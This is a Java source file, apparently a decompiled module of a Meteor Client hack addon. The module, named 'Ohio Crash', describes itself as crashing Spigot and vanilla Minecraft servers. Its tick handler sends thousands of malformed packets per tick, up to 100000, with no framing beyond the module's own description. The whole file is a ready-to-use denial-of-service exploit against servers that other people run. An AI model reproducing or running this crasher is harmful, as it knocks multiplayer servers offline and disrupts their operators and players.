package com.x310.clarity.modules.crashers;

import com.x310.clarity.Main;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.settings.BoolSetting;
import meteordevelopment.meteorclient.settings.IntSetting;
import meteordevelopment.meteorclient.settings.Setting;
import meteordevelopment.meteorclient.settings.SettingGroup;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.class_1799;
import net.minecraft.class_1802;
import net.minecraft.class_634;
import net.minecraft.class_7640;

public class OhioCrash extends Module {
   private final SettingGroup sg;
   private final Setting<Boolean> disableOnLeave;
   private final Setting<Integer> buffer;

   public OhioCrash() {
      super(Main.CRASH_GROUP, "Ohio Crash", "Crashes Spigot & Vanilla Servers");
      this.sg = this.settings.createGroup("recipe");
      this.disableOnLeave = this.sg.add(((BoolSetting.Builder)((BoolSetting.Builder)((BoolSetting.Builder)(new BoolSetting.Builder()).name("disable-on-leave")).description("Disables spam when you leave a server.")).defaultValue(true)).build());
      this.buffer = this.sg.add(((IntSetting.Builder)((IntSetting.Builder)((IntSetting.Builder)(new IntSetting.Builder()).name("Amount")).description("Amount of packets to send every tick")).defaultValue(3000)).min(1).max(100000).sliderMax(100000).build());
   }

   @EventHandler
   private void onGameLeft(GameLeftEvent event) {
      if ((Boolean)this.disableOnLeave.get()) {
         this.toggle();
      }

   }

   @EventHandler
   private void onTick(TickEvent.Post event) {
      if (this.mc.field_1724 != null && this.mc.method_1562() != null) {
         class_634 handler = this.mc.method_1562();

         for(int i = 0; i < (Integer)this.buffer.get(); ++i) {
            new class_1799(class_1802.field_8477, Integer.MAX_VALUE);
            handler.method_52787(new class_7640(-1));
         }

      }
   }
}
